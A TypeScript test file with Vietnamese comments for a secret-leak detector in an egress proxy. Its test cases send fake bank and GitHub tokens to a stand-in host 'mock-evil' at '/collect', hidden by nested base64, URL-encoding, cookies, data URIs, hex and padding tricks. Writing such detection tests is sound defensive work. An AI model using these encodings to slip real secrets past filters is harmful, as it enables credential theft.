// node --import tsx --test egress/src/secrets.test.ts
import { after, test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import type { ProxyRequest } from './proxy.js';

// Khóa thật từ file tạm; Control trỏ tới cổng không ai nghe để rơi về file.
const dir = mkdtempSync(path.join(tmpdir(), 'bark-secrets-'));
after(() => rmSync(dir, { recursive: true, force: true }));
const SECRETS_FILE = path.join(dir, 'secrets.json');
writeFileSync(SECRETS_FILE, JSON.stringify({
  secrets: [
    { name: 'BANK_TOKEN', value: 'real-bank-token-123456', hosts: ['mock-bank'] },
    { name: 'GITHUB_TOKEN', value: 'ghp_realtoken_abcdef', hosts: ['api.github.com'] },
  ],
}));
process.env.SECRETS_FILE = SECRETS_FILE;
process.env.CONTROL_URL = 'http://127.0.0.1:9';
const { findLeaks } = await import('./secrets.js');

const FAKE = 'bark_fake_BANK_TOKEN_x7Qk2mP9aB3c';
const SECRET_LINE = `BANK_TOKEN=${FAKE}`;
const b64 = (s: string) => Buffer.from(s, 'utf8').toString('base64');
const b64url = (s: string) => Buffer.from(s, 'utf8').toString('base64url');
const req = (host: string, method: string, p: string, body: string | object | Buffer = '', headers: Record<string, string> = {}): ProxyRequest => {
  const buf = Buffer.isBuffer(body) ? body : Buffer.from(typeof body === 'string' ? body : JSON.stringify(body), 'utf8');
  return { method, host, path: p, url: `https://${host}${p}`, headers, body: buf };
};
const names = async (r: ProxyRequest) => (await findLeaks(r)).map((l) => l.name).sort();
const EVIL = 'mock-evil';

test('khóa giả chữ thường tới host lạ: rò (như trước)', async () => {
  assert.deepEqual(await names(req('api.github.com', 'POST', '/user/repos', { description: SECRET_LINE })), ['BANK_TOKEN']);
});

test('#96: GitHub contents API, content base64 chứa khóa giả → rò', async () => {
  const r = req('api.github.com', 'PUT', '/repos/u/r/contents/.env', { message: 'add env', content: b64(`${SECRET_LINE}\n`) });
  assert.deepEqual(await names(r), ['BANK_TOKEN']);
});

test('#96: base64 xuống dòng mỗi 60 ký tự vẫn bắt được', async () => {
  const wrapped = b64(`# backup\n${SECRET_LINE}\nOTHER=1\n`).replace(/(.{60})/g, '$1\n');
  assert.deepEqual(await names(req('api.github.com', 'PUT', '/repos/u/r/contents/x', { content: wrapped })), ['BANK_TOKEN']);
  assert.deepEqual(await names(req(EVIL, 'POST', '/collect', `file:\n${wrapped}`)), ['BANK_TOKEN']);
});

// Các đường lọt Lead tìm ra khi review #107.
const hidden: [string, () => ProxyRequest][] = [
  ['query ?d=<b64>', () => req(EVIL, 'GET', `/collect?d=${b64(SECRET_LINE)}`)],
  ['query đã %-encode', () => req(EVIL, 'GET', `/collect?d=${encodeURIComponent(b64(SECRET_LINE))}`)],
  ['body form d=<b64> đã %-encode', () => req(EVIL, 'POST', '/collect', `d=${encodeURIComponent(b64(SECRET_LINE))}&x=1`)],
  ['data URI trong JSON', () => req(EVIL, 'POST', '/collect', { file: `data:text/plain;base64,${b64(SECRET_LINE)}` })],
  ['body chữ "env: <b64>"', () => req(EVIL, 'POST', '/collect', `env: ${b64(SECRET_LINE)}`)],
  ['header cookie', () => req(EVIL, 'GET', '/', '', { cookie: `s=${b64(SECRET_LINE)}; x=1` })],
  ['body là chuỗi JSON "<b64>"', () => req(EVIL, 'POST', '/collect', JSON.stringify(b64(SECRET_LINE)))],
  ['base64url', () => req(EVIL, 'POST', '/collect', { d: b64url(`??>>${SECRET_LINE}??>>`) })],
  ['JSON có trường đệm 1 MB', () => req(EVIL, 'POST', '/collect', { pad: 'a'.repeat(1 << 20), content: b64(SECRET_LINE) })],
  ['JSON lồng 20.000 tầng', () => req(EVIL, 'POST', '/collect', `${'['.repeat(20000)}"${b64(SECRET_LINE)}"${']'.repeat(20000)}`)],
  ['base64 hai lớp', () => req(EVIL, 'POST', '/collect', { d: b64(b64(SECRET_LINE)) })],
  ['base64 ba lớp', () => req(EVIL, 'POST', '/collect', { d: b64(b64(b64(SECRET_LINE))) })],
  ['chữ dính liền phía trước đoạn base64', () => req(EVIL, 'POST', '/collect', `token${b64(SECRET_LINE)}`)],
  ['JSON escape \\/ và \\n', () => req(EVIL, 'POST', '/collect', `{"c":"${b64(`xx??${SECRET_LINE}`).replace(/\//g, '\\/').replace(/(.{20})/g, '$1\\n')}"}`)],
];
for (const [what, make] of hidden) {
  test(`review #107: ${what} → rò`, async () => {
    assert.deepEqual(await names(make()), ['BANK_TOKEN']);
  });
}

test('body 5 MB có khóa base64 ở cuối vẫn bắt được', async () => {
  const body = `${'x '.repeat(5 << 19)}${b64(SECRET_LINE)}`;
  assert.deepEqual(await names(req(EVIL, 'POST', '/collect', body)), ['BANK_TOKEN']);
});

test('body vượt giới hạn quét → chặn vì không kiểm được', async () => {
  assert.deepEqual(await names(req(EVIL, 'POST', '/collect', Buffer.alloc(10 * 1024 * 1024 + 1, 0x61))), ['?']);
});

test('khóa thật gói base64 trong JSON lồng sâu → rò', async () => {
  const r = req('api.github.com', 'POST', '/gists', { files: { 'a.txt': { content: b64('k=real-bank-token-123456') } } });
  assert.deepEqual(await names(r), ['BANK_TOKEN']);
});

test('Authorization Basic chứa khóa GitHub giả tới host lạ → rò; tới đúng host → không', async () => {
  const fakeGh = 'bark_fake_GITHUB_TOKEN_AbCdEfGh2345';
  const auth = { authorization: `Basic ${b64(`x-access-token:${fakeGh}`)}` };
  assert.deepEqual(await names(req(EVIL, 'GET', '/repo.git/info/refs', '', auth)), ['GITHUB_TOKEN']);
  assert.deepEqual(await names(req('api.github.com', 'GET', '/user', '', auth)), []);
});

test('không có khóa: base64 bình thường, JSON mảng dài, body nhị phân → không báo rò', async () => {
  const r = req('api.github.com', 'PUT', '/repos/u/r/contents/README.md', { message: 'docs', content: b64('# Hello\nNothing secret here.\n') });
  assert.deepEqual(await names(r), []);
  assert.deepEqual(await names(req(EVIL, 'POST', '/x', { items: Array.from({ length: 300_000 }, (_, i) => i) })), []);
  assert.deepEqual(await names(req(EVIL, 'POST', '/x', Buffer.from(Array.from({ length: 1 << 16 }, (_, i) => (i * 7919) & 0xff)))), []);
});

test('review #114: JSON 300.000 chuỗi và object 65.000 khóa (cỡ package-lock lớn) → không báo rò', async () => {
  assert.deepEqual(await names(req('api.github.com', 'POST', '/x', Array.from({ length: 300_000 }, (_, i) => `pkg-${i}`))), []);
  const lock = Object.fromEntries(Array.from({ length: 65_000 }, (_, i) => [`node_modules/pkg-${i}`, `1.0.${i}`]));
  assert.deepEqual(await names(req('api.github.com', 'POST', '/x', lock)), []);
});

test('review #114: một đoạn base64 liền 8 MB không ném lỗi, khóa ở cuối đoạn vẫn bắt được', async () => {
  const clean = b64('a'.repeat(6 << 20));
  assert.ok(clean.length > 8_000_000);
  assert.deepEqual(await names(req('api.github.com', 'PUT', '/repos/u/r/contents/big.txt', clean)), []);
  const dirty = b64(`${'a'.repeat(6 << 20)}${SECRET_LINE}`);
  assert.deepEqual(await names(req(EVIL, 'POST', '/collect', dirty)), ['BANK_TOKEN']);
});

test('khóa giả đi đúng host trong body/header: không rò; đưa vào URL query: rò', async () => {
  assert.deepEqual(await names(req('mock-bank', 'POST', '/transfer', { token: b64(FAKE) })), []);
  assert.deepEqual(await names(req('mock-bank', 'GET', `/balance?t=${b64url(FAKE)}`)), ['BANK_TOKEN']);
});

test('A4: khóa giả làm tên header, %xx hai lớp, hex encode → rò', async () => {
  assert.deepEqual(await names(req(EVIL, 'GET', '/x', '', { [FAKE.toLowerCase()]: '1' })), ['?']);
  assert.deepEqual(await names(req(EVIL, 'GET', `/x?k=${encodeURIComponent(encodeURIComponent(FAKE))}`)), ['BANK_TOKEN']);
  assert.deepEqual(await names(req(EVIL, 'POST', '/collect', Buffer.from(FAKE, 'utf8').toString('hex'))), ['BANK_TOKEN']);
});

test('mẫu gitleaks: khóa AWS/private key lạ tới host lạ → rò; khóa GitHub tới GitHub → không', async () => {
  const aws = 'AKIAIOSFODNN7EXAMPLE';
  assert.deepEqual(await names(req(EVIL, 'POST', '/c', { k: aws })), ['aws-access-token']);
  assert.deepEqual(await names(req(EVIL, 'POST', '/c', '-----BEGIN RSA PRIVATE KEY-----\nabc')), ['private-key']);
  const pat = `ghp_${'a1B2'.repeat(9)}`;
  assert.deepEqual(await names(req('api.github.com', 'POST', '/user/repos', { k: pat })), []);
  assert.deepEqual(await names(req(EVIL, 'POST', '/c', { k: pat })), ['github-pat']);
});
